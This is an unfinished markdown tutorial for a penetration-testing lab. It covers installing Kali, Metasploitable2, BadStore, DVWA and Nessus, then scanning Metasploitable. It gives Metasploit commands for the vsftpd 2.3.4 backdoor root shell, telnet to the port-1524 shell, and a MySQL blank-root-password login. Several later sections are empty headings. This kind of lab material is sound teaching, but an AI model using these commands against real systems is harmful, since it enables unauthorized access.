# Overview:
* This guide will take you through the setup process of Kali Linux, Metasploitable, BadStore, and DVWA. 
* It will also go over the basics of Metasploit, BurpSuite, and Nessus; Using them to assess vulnerabilities on our target machines.
* We will also do some basic exploitations on our three target machines(for educational purposes only).

# Setup:
## VMWare:
* Download VMWare from [here](https://www.vmware.com/products/workstation-player/workstation-player-evaluation.html).
## Kali Linux:
* Download the Kali Linux 2019 ISO file from [here](https://www.kali.org/downloads/) and put it in a folder with your other VM's.
* Open VMWare and click "Open a virtual machine". Then, browse to the downloaded Kali ISO(or VMX) and click open on it.
* You can edit the virtual machine setting as you wish, but make sure all the VM's are on the same network(ex. VMnet0).
* Username should be "root" and password should be "toor".
## Metasploitable2:
* You can download metasploitable2 from [here](https://docs.rapid7.com/metasploit/metasploitable-2/).
* Set up the VM as we did with Kali Linux.
## BadStore:
* Download BadStore from [here](https://www.vulnhub.com/entry/badstore-123,41/) and set up same as before.
## DVWA:
* Either create another Kali Machine for DVWA or use the same Kali as set up before.
* Once the machine is set up, follow [this guide](https://www.yeahhub.com/install-dvwa-kali-linux/) to add DVWA.
## Nessus:
* Register at this [link.](https://www.tenable.com/products/nessus/nessus-essentials)
* Download Nessus for Kali [here.](https://www.tenable.com/downloads/nessus?loginAttempted=true)
* `sudo dpkg -i Nessus-8.11.0-debian_amd64.deb`
* `systemctl start nessusd.service`
* Go to `https://kali:8834/`
* Type in the activation code
* Create an account
* Wait for Nessus to initialize

# Assessing Vulnerabilities:
## Metasploit on Metasploitable
### Nmap port scan
* Open up the metasploit console in terminal on our Kali Linux box by typing `msfconsole`
* Next, run a simple **port scan** on our target with the following command(192.168.1.83 is my target's IP. Switch with yours):
```
db_nmap -v -T4 -PA -sV --version-all --osscan-guess -A -sS -p 1-65535 192.168.1.83
```
* Now, we can see the list of open ports by typing `services`. We can check the open ports for vulnerabilities and potentially gain access to the system.
* A few open ports that are exploitable are ports 21, 1524, and 3306. These are not the only exploitable ports.
* We can either use Google or Metasploit's internal system to look for an exploit for each port.
### For **port 21 (vsftpd 2.3.4)** we can do the following:
```
search vsftpd
```
* We can now use the shown exploit by typing the following:
```
use exploit/unix/ftp/vsftpd_234_backdoor
```
* We need to now configure the exploit to work on our target machine. Use `info` command to look at the variables and type the following:
```
set RHOST 192.168.1.83(TARGET IP)
set RPORT 21
run
```
* We now have an open shell as the root user
### For **port 1524** we can use google to find an exploit and type the following:
```
telnet 192.168.1.83(TARGET IP) 1524
```
* We now have an open telnet shell into our target machine
### For **port 3306 (MYSQL 5.0.5.1)** we can do the following:
```
search MYSQL 5.0.5.1
```
* A few exploits came up and I decided to use the one below:
```
use scanner/mysql/mysql_login
set RHOST 192.168.1.83(TARGET IP)
set RPORT 3306
set USERNAME root
set USER_AS_PASS true
set BLANK_PASSWORDS true
run
```
* This will attempt to login to MYSQL with default root username with a blank password or with root as the password.
* If this didn't work we could have created a password file and used that to test many default passwords at once.
* The output shows us that the username is root and there is no password.
* We can now run the following:
```
MySQL -h 192.168.1.83(TARGET IP) -u root
```

## BurpSuite

## Nessus


# Exploiting Target Machines:
## Metasploitable

## Badstore

## DVWA:


# Notes:

# Sources:
